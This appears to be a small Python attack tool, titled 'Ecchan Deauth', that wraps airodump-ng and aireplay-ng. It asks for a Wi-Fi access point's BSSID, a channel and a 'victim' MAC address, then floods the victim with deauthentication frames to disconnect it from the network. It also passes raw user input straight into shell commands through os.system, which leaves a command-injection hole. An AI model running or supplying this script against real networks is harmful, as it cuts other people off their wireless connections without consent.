import os
import time

os.system('figlet Ecchan Deauth')

BSSID = input("BSSID WIFI:")
CHANNEL = input("CHANNEL:")
TARGET = input("MAC VICTIM:")
TOTAL = input("Total Deauth:")
os.system(f'xterm -geometry 80x12 -e "sudo airodump-ng --bssid {BSSID} -c {CHANNEL} wlan0mon" &')

time.sleep(5)
os.system(f'sudo aireplay-ng --deauth {TOTAL} -a {BSSID} -c {TARGET} wlan0mon')
